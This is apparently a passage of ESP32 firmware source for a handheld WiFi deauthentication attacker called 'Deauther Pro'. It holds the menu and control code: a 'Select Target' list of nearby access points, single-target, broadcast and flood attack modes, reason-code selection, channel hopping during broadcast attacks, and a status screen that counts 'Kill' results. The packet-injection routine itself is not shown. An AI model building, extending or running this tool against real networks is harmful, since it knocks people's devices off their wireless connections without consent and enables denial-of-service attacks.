// SCREEN: WiFi List  (✅ CLEAN AP NAME ONLY)
// =================================================
void screenDeauthWifiList() {
    if (ap_count == 0) {
        drawDeauthInfo("Select Target", "No networks found", "Press BACK", "", "");
        if (isDebouncedPress(BTN_BACK)) backDeauthScreen();
        return;
    }

    // Build display strings — clean AP name only, no RSSI, no bars, no lock
    static String displayItems[DEAUTHER_MAX_NETWORKS];
    for (int i = 0; i < ap_count; i++) {
        String text = deauthSSID[i];
        if (text.length() == 0) text = "<Hidden>";
        if (text.length() > 18) text = text.substring(0, 17) + "~";
        displayItems[i] = text;
    }

    const char* items[DEAUTHER_MAX_NETWORKS];
    for (int i = 0; i < ap_count; i++) items[i] = displayItems[i].c_str();

    // Sync cursor <-> selection
    if (deauth_cursor >= ap_count) deauth_cursor = ap_count - 1;
    if (deauth_cursor < 0) deauth_cursor = 0;
    deauthSelectedNetwork = deauth_cursor;

    drawDeauthMenu("Select Target", items, ap_count);

    // Footer info — channel + RSSI only for the currently selected AP
    u8g2.setFont(u8g2_font_5x8_tr);
    u8g2.setCursor(2, 62);
    u8g2.print(deauthSelectedNetwork + 1);
    u8g2.print("/");
    u8g2.print(ap_count);
    u8g2.setCursor(50, 62);
    u8g2.print("CH");
    u8g2.print(deauthChannels[deauthSelectedNetwork]);
    u8g2.setCursor(88, 62);
    u8g2.print(deauthRSSI[deauthSelectedNetwork]);
    u8g2.print("dB");
    u8g2.sendBuffer();

    if (isDebouncedPress(BTN_UP)) {
        deauth_cursor = (deauth_cursor - 1 + ap_count) % ap_count;
        deauthSelectedNetwork = deauth_cursor;
        lastScreenUpdate = 0;
    }
    if (isDebouncedPress(BTN_DOWN)) {
        deauth_cursor = (deauth_cursor + 1) % ap_count;
        deauthSelectedNetwork = deauth_cursor;
        lastScreenUpdate = 0;
    }
    if (isDebouncedPress(BTN_SELECT)) {
        goDeauthScreen(DEAUTH_DEAUTH);
    }
    if (isDebouncedPress(BTN_BACK)) {
        backDeauthScreen();
    }
}

// =================================================
// SCREEN: Status
// =================================================
void screenDeauthStatus() {
    char line1[24];
    char line2[24];
    char line3[24];

    if (deauth_type == 0 && deauthSelectedNetwork < ap_count) {
        String target = deauthSSID[deauthSelectedNetwork];
        if (target.length() > 14) target = target.substring(0, 12) + "..";
        snprintf(line1, sizeof(line1), "T: %s", target.c_str());
    } else if (deauth_type == 1) {
        snprintf(line1, sizeof(line1), "T: ALL Broadcast");
    } else if (deauth_type == 2) {
        snprintf(line1, sizeof(line1), "T: ALL Flood");
    } else {
        snprintf(line1, sizeof(line1), "T: None");
    }

    snprintf(line2, sizeof(line2), "Kill: %d", deauth_eliminated);

    const char* modeName = "Normal";
    switch(currentAttackMode) {
        case ATTACK_MODE_NORMAL: modeName = "Norm"; break;
        case ATTACK_MODE_BROADCAST: modeName = "Brdc"; break;
        case ATTACK_MODE_FLOOD: modeName = "Fld"; break;
    }
    snprintf(line3, sizeof(line3), "M:%s R:%d", modeName, reasonCodes[currentReasonIdx]);

    drawDeauthInfo("Deauth Status",
                   deauth_active ? "ACTIVE" : "INACTIVE",
                   line1, line2, line3);

    if (isDebouncedPress(BTN_BACK)) {
        if (deauth_active) {
            stopDeauth();
        }
        goDeauthScreen(DEAUTH_MAIN);
    }
}

// =================================================
// SETUP  (✅ Single splash → straight to menu)
// =================================================
void deautherSetup() {
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(100);

    deauth_currentScreen = DEAUTH_MAIN;
    deauth_lastScreen = DEAUTH_MAIN;
    deauth_cursor = 0;
    deauth_scrollTop = 0;
    deauth_active = false;
    deauthExiting = false;
    deauth_processing = false;
    lastButtonPressTime = 0;
    lastScreenUpdate = 0;
    currentAttackMode = ATTACK_MODE_NORMAL;
    currentReasonIdx = 0;
    autoCycleRunning = false;
    deauth_task_running = false;
    deauth_stop_requested = false;
    deauth_packets_sent = 0;
    clearPopup();

    // =================================================
    // SINGLE SPLASH SCREEN
    // =================================================
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x13_tr);
    int w = u8g2.getStrWidth("Deauther Pro");
    u8g2.setCursor((128 - w) / 2, 24);
    u8g2.print("Deauther Pro");

    u8g2.setFont(u8g2_font_6x10_tr);
    CenteredStr(42, "Initializing...");
    CenteredStr(58, "Please wait");

    u8g2.sendBuffer();
    delay(600);

    // =================================================
    // SCAN NETWORKS (no splash screens — silent)
    // =================================================
    scanDeauthNetworks();

    // =================================================
    // GO STRAIGHT TO MAIN MENU
    // =================================================
    goDeauthScreen(DEAUTH_MAIN);
    screenDeauthMain();

    Serial.println("✅ Deauther Pro initialized");
    Serial.printf("📡 APs found: %d\n", ap_count);
}

// =================================================
// LOOP
// =================================================
void deautherLoop() {
    if (deauthExiting) {
        deautherCleanup();
        return;
    }

    if (drawPopupIfActive()) {
        delay(50);
        return;
    }

    if (deauth_active && deauth_type == 1) {
        if (deauth_curr_channel > DEAUTHER_CHANNEL_MAX) deauth_curr_channel = 1;
        esp_wifi_set_channel(deauth_curr_channel, WIFI_SECOND_CHAN_NONE);
        deauth_curr_channel++;
        delay(20);
    }

    if (millis() - lastScreenUpdate > SCREEN_UPDATE_INTERVAL) {
        switch(deauth_currentScreen) {
            case DEAUTH_MAIN:         screenDeauthMain();        break;
            case DEAUTH_WIFI_LIST:    screenDeauthWifiList();    break;
            case DEAUTH_DEAUTH:       screenDeauthTarget();      break;
            case DEAUTH_STATUS:       screenDeauthStatus();      break;
            case DEAUTH_SETTINGS:     screenDeauthSettings();    break;
            case DEAUTH_MODE_SELECT:  screenAttackMode();        break;
            case DEAUTH_REASON_SELECT:screenReasonSelect();      break;
            default:                  screenDeauthMain();        break;
        }
        lastScreenUpdate = millis();
    }

    delay(10);
}

// =================================================
// CLEANUP
// =================================================
void deautherCleanup() {
    Serial.println("🧹 Deauther cleanup...");

    if (deauth_active) {
        stopDeauth();
        delay(100);
    }

    deauth_stop_requested = true;

    if (deauth_task_handle != NULL) {
        vTaskDelete(deauth_task_handle);
        deauth_task_handle = NULL;
    }

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    delay(50);
    Serial.println("  ✅ Promiscuous disabled");

    deauth_active = false;
    deauth_task_running = false;
    deauth_isScanning = false;
    autoCycleRunning = false;
    deauth_currentScreen = DEAUTH_MAIN;
    deauth_cursor = 0;
    deauth_scrollTop = 0;
    ap_count = 0;
    deauth_eliminated = 0;
    deauth_curr_channel = 1;
    deauthExiting = false;
    deauth_processing = false;
    currentReasonIdx = 0;
    deauth_packets_sent = 0;
    clearPopup();

    WiFi.disconnect(true);
    WiFi.mode(WIFI_OFF);
    delay(100);
    Serial.println("  ✅ WiFi reset");

    u8g2.clearBuffer();
    u8g2.sendBuffer();
    delay(50);

    Serial.println("✅ Deauther cleanup complete");
    exitModule();
}